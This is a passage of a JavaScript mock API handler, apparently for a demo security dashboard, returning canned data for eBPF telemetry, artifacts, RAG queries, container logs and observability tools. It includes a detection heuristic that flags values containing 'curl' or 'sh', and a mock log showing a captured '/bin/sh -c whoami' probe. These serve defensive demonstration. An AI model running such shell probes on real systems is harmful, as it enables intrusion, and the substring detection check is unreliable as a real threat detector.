  if (path.startsWith('/v1/shinra/events') && method === 'GET') return state.shinraEvents
  if (path === '/v1/shinra/events' && method === 'POST') {
    const ev = { id: Date.now(), timestamp: new Date().toISOString(), ...body }
    state.shinraEvents.unshift(ev)
    return { ...ev, message: 'événement enregistré avec succès' }
  }
  if (path.startsWith('/v1/shinra/artifacts') && method === 'GET') return state.shinraArtifacts
  if (path === '/v1/shinra/artifacts' && method === 'POST') {
    const art = { id: Date.now(), event_id: Number(body.event_id), artifact_type: body.artifact_type || body.type, value: body.value, confidence: Number(body.confidence ?? 0.8), extracted_at: new Date().toISOString() }
    state.shinraArtifacts.unshift(art)
    return { ...art, message: 'artefact extrait avec succès' }
  }
  if (path === '/v1/shinra/rag/stats') {
    return { total_vectors: state.shinraRag.length, model: 'tfidf-local', status: 'ready' }
  }
  if (path === '/v1/shinra/rag/artifacts' && method === 'POST') {
    const id = `vec-${Date.now()}`
    state.shinraRag.unshift({ id, ...body })
    return { id, status: 'added' }
  }
  if (path === '/v1/shinra/rag/artifacts' && method === 'DELETE') {
    const n = state.shinraRag.length
    state.shinraRag = []
    return { status: 'cleared', deleted: n }
  }
  const ragDel = path.match(/^\/v1\/shinra\/rag\/artifacts\/([^/]+)$/)
  if (ragDel && method === 'DELETE') {
    state.shinraRag = state.shinraRag.filter((v) => v.id !== ragDel[1])
    return { status: 'deleted', id: ragDel[1] }
  }
  if (path === '/v1/shinra/rag/query' && method === 'POST') {
    const q = String(body?.query || '').toLowerCase()
    const results = state.shinraRag
      .map((v) => ({ ...v, score: String(v.value || '').toLowerCase().includes(q) ? 0.92 : 0.41 }))
      .slice(0, Number(body?.top_k || 5))
    return { results }
  }
  if (path === '/v1/shinra/rag/correlate' && method === 'POST') {
    return { correlations: state.shinraRag.map((v) => ({ id: v.id, artifact_type: v.artifact_type, value: v.value, similarity: 0.78 })) }
  }
  if (path === '/v1/shinra/rag/analyze' && method === 'POST') {
    const val = String(body?.artifact_value || '')
    return {
      artifact_type: body?.artifact_type || 'unknown',
      risk_score: val.includes('curl') || val.includes('sh') ? 0.9 : 0.55,
      indicators: ['pattern_match', val.length > 20 ? 'high_entropy' : 'short_payload'],
      recommendation: 'Isoler le processus source et bloquer l’IP émettrice.',
    }
  }
  if (path === '/v1/shinra/containers' && method === 'GET') return state.shinraContainers
  if (path.startsWith('/v1/shinra/containers/cleanup') && method === 'POST') {
    return { status: 'cleanup_completed', removed: 0 }
  }
  const cntStats = path.match(/^\/v1\/shinra\/containers\/([^/]+)\/stats$/)
  if (cntStats) return { container_id: cntStats[1], cpu_percent: 1.2, memory_mb: 54, network_rx_kb: 420, network_tx_kb: 118 }
  const cntLogs = path.match(/^\/v1\/shinra\/containers\/([^/]+)\/logs$/)
  if (cntLogs) return { container_id: cntLogs[1], tail: 100, logs: `[${minsAgo(3)}] sshd: Accepted probe from 198.51.100.7\n[${minsAgo(2)}] eBPF: captured execve /bin/sh -c whoami` }

  // Observability & Sentry
  if (path.startsWith('/v1/observability/prometheus/api/v1/query')) {
    return { status: 'success', data: { resultType: 'vector', result: [{ metric: { instance: 'aetherium-api:8080', job: 'aetherium' }, value: [Math.floor(Date.now() / 1000), '1'] }] } }
  }
  if (path.startsWith('/v1/observability/alertmanager/api/v2/alerts')) {
    return [{ labels: { alertname: 'HighLatency', severity: 'warning', service: 'ledger-core' }, annotations: { summary: 'P99 > 850ms sur prod-eu-west' }, status: { state: 'active' }, startsAt: minsAgo(90) }]
  }
  if (path.startsWith('/v1/observability/alertmanager/api/v2/silences')) {
    return [{ id: 'sil-demo-01', comment: 'Fenêtre de maintenance planifiée', status: { state: 'active' }, startsAt: minsAgo(30), endsAt: new Date(now + 3600_000).toISOString(), createdBy: 'a.martin' }]
  }
  if (path.startsWith('/v1/observability/grafana/api/search')) {
    return [
      { id: 1, uid: 'aeth-core', title: 'Aetherium Gateway — SLO & Latence', url: '/d/aeth-core', type: 'dash-db', folderTitle: 'Platform' },
      { id: 2, uid: 'shinra-ebpf', title: 'Shinra — Télémétrie eBPF', url: '/d/shinra-ebpf', type: 'dash-db', folderTitle: 'Security' },
    ]
  }
  if (path.startsWith('/v1/sentry/0/organizations/')) {
    return [{ slug: 'aetherium', name: 'Aetherium Sovereign', status: { id: 'active' } }]
  }
  if (path.startsWith('/v1/sentry/0/projects/')) {
    return [{ slug: 'aetherium-api', name: 'aetherium-api', platform: 'rust' }, { slug: 'aetherium-react', name: 'aetherium-react', platform: 'javascript-react' }]
  }
  if (path.match(/^\/v1\/sentry\/0\/organizations\/[^/]+\/issues/)) {
    return [{ id: 'SENTRY-42', title: 'Timeout sur upstream Prometheus', level: 'warning', count: '7', status: 'unresolved', lastSeen: minsAgo(18), culprit: 'proxy::prometheus' }]
  }

  return {}
}
